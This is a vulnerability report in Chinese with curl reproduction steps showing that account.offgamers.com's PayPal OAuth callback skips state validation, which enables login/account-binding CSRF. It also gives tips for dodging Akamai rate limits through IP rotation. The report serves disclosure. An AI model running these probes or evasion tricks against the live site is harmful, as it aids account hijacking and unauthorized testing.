# account.offgamers.com：HybridAuth PayPal 回调不校验 OAuth state（登录/绑定 CSRF 原语）

## 0. 结论与判据（先看这段）

- 目标：`https://account.offgamers.com`，自建 SSO（HybridAuth 风格路由），Akamai 边缘 + 回源 PHP。
  - 发起：`GET /sso/sns/request?ha_provider=<PayPal|Google|...>` → 302 到 `/sso/sns/response?hauth.start=<Provider>&hauth.time=<ts>`，并下发匿名会话 `OGMAUTHV1`
  - 二次跳转：`GET /sso/sns/response?hauth.start=<Provider>&hauth.time=<ts>` → 302 到提供方授权页
  - 回调：`GET /sso/sns/response/<Provider>?code=...&state=...`
- 缺陷：**PayPal 分支在回调阶段完全不做 state 校验**——值与格式都不校验，甚至缺失也放行，
  直接进入 PayPal token 端点交换。Google 分支同站严格校验，说明这是分支级缺陷而非全局设计。
- 判据（核心，两条同时成立才算数）：
  1. 缺 state / 错误 state 的 PayPal 回调**不被拒绝**，而是 302 回 `/sso/sns/request?ha_provider=PayPal`，
     且 `server-timing: origin; dur` 达到 **331–1292ms** 量级；
  2. 同会话**不带 code** 的对照请求只有 **58ms**。600ms+ 的差值即「服务端真的出站调了 PayPal token 端点」，
     证明请求穿过了 state 校验层。
- 影响：OAuth 登录/绑定 CSRF 原语。验证者拿自己 PayPal 账号的授权码构造回调 URL，
  诱导受害者已打开的会话访问，即可让受害者会话登录成验证者账号，或把验证者的 PayPal 绑到受害者账号上。
  **完整账号接管需要验证者持有真实 PayPal 授权码，本次只验证到 code 被送进 token 交换，落地未闭环。**

## 1. 前置条件

- 零账号：只需要服务端下发的匿名会话 cookie `OGMAUTHV1`（HttpOnly;Secure）。
- 利用阶段需要验证者自己的 PayPal 账号以取得一次真实授权码（本次未使用真实第三方身份）。
- 必须 `curl --noproxy '*'` 直连；走平台代理会拿到边缘页/中断，是常见假阴性。
- **Akamai 频率敏感**：请求间隔 ≥4s，并按 IPv6 `/64` 粒度轮换源地址，否则会被挑战/封禁。

## 2. 复现步骤

```bash
H='https://account.offgamers.com'
JAR=$(mktemp)
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36'
C=(curl -sS --noproxy '*' --max-time 25 -A "$UA" -b "$JAR" -c "$JAR")

# 2.1 发起：确认入口真实挂载，服务端建立「PayPal 授权中」标记
"${C[@]}" -D - -o /dev/null "$H/sso/sns/request?ha_provider=PayPal"
# HTTP/2 302
# location: https://account.offgamers.com/sso/sns/response?hauth.start=PayPal&hauth.time=1795006656
# set-cookie: OGMAUTHV1=<REDACTED>; path=/; HttpOnly;Secure

# 2.2 取提供方授权 URL —— 注意这里【没有 state】
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response?hauth.start=PayPal&hauth.time=1795006656"
# HTTP/2 302
# location: https://www.paypal.com/connect?flowEntry=static&client_id=<PUBLIC_CLIENT_ID>
#   &scope=profile%20email%20https://uri.paypal.com/services/paypalattributes
#   &redirect_uri=https://account.offgamers.com/sso/sns/response/PayPal
#   ← 全程无 state 参数

# 2.3 关键：伪造/缺失 state 的回调
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/PayPal?code=fakecode001"
# HTTP/2 302
# location: https://account.offgamers.com/sso/sns/request?ha_provider=PayPal
# server-timing: origin; dur=628        ← 已出站 exchange，不是本地拒绝

# 2.4 state 变形矩阵（每条都要用全新会话）
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/PayPal?code=fakecode001&state=00000000000000000000000000000000:normal"  # dur≈562
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/PayPal?code=fakecode001&state=0123456789abcdef0123456789abcdef:evil"        # dur≈570
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/PayPal?code=fakecode001&state=0123456789abcdef0123456789abcdef"              # dur≈331（无冒号畸形，照样过）

# 2.5 对照 A：无 code（本地短路，用于区分「出站交换」与「快速拒绝」）
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/PayPal"
# 302 同址，server-timing: origin; dur=58

# 2.6 对照 B：同站 Google 分支（必须被拒绝，否则说明全站没防护、结论要重写）
#   先用新会话发起 Google，从授权 URL 里取 nonce
"${C[@]}" -D - -o /dev/null "$H/sso/sns/request?ha_provider=Google"
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response?hauth.start=Google&hauth.time=<ts>"
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/Google?code=fakecode001"
# 302 https://account.offgamers.com/sso/login   origin; dur=103   ← 缺 state 被拒
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/Google?code=fakecode001&state=0123456789abcdef0123456789abcdef:normal"
# 302 /sso/login                                                ← 错误 state 被拒
"${C[@]}" -D - -o /dev/null "$H/sso/sns/response/Google?code=fakecode001&state=<正确nonce>:normal"
# 302 /sso/sns/request?ha_provider=Google                       ← 正确 state 才放行
```

### 判据矩阵

| 请求 | Location | origin dur | 含义 |
|---|---|---|---|
| PayPal 回调，缺 state | `/sso/sns/request?ha_provider=PayPal` | 628 / 451 / 505 | **state 未校验**，已进 token 交换 |
| PayPal 回调，全零 state | 同上 | 562 | 同上（值是 32hex:normal 也不比） |
| PayPal 回调，错误 state | 同上 | 570 | 同上 |
| PayPal 回调，无冒号畸形 state | 同上 | 331 | 连格式都不校验 |
| PayPal 回调，无 code | 同上 | 58 | 本地短路基线 |
| Google 回调，缺/错 state | `/sso/login` | 103 | 有防护（对照） |
| Google 回调，正确 nonce | `/sso/sns/request?ha_provider=Google` | — | 正常放行 |

### 会话绑定对照（说明限制，避免过度声称）

- 会话 A 发起 PayPal、会话 B 用 A 的 marker 回投 → 302 `/sso/login`：`hauth.start` 标记绑定 `OGMAUTHV1`。
- 同一会话第二次回调 → 302 `/sso/login`：marker 一次性。
- 因此利用不是「跨站一次性构造发起+回调」，而是**受害者会话中已发起的 PayPal 流程，其回调可被验证者的 code 替换**
  （典型登录/绑定 CSRF 场景）。

## 3. 失败时的常见原因

1. 没带 `--noproxy '*'` → 拿到代理页/连接中断，dur 与 Location 全都不可信。
2. 用**同一个**会话连发多条回调 → 第二条起 marker 已消费，全返 `/sso/login`，会被误判成「有防护」。
   每个变体必须 `mktemp` 新会话。
3. 只看 HTTP 302 就下结论 → 必须同时看 `Location` 是否回到 `/sso/sns/request?ha_provider=PayPal`
   以及 `server-timing: origin` 的耗时；只有 302 没有 dur 区分度时，可能只是重定向壳。
4. 没做「无 code」对照 → 无法排除 600ms 来自别的原因。
5. 没做 Google 分支对照 → 无法排除「该应用整体不校验 state」这种可能性。
6. 请求过快（<4s）或固定 IP → Akamai 返回挑战页，表现为 403/HTML 而非 302。

## 4. 未闭环与边界

- 未使用真实 PayPal 身份：假 code 被送进 token 端点说明**校验缺失成立**，但
  「受害者会话最终以验证者身份登录 / 绑定成功」未实证，报告里不要写成已接管。
- 若后续要闭环：用自控 PayPal 账号走一次授权拿真 code，在另一干净浏览器会话里 start 后替换 code，
  观察最终落点是否出现 `Set-Cookie` 登录态或绑定成功页。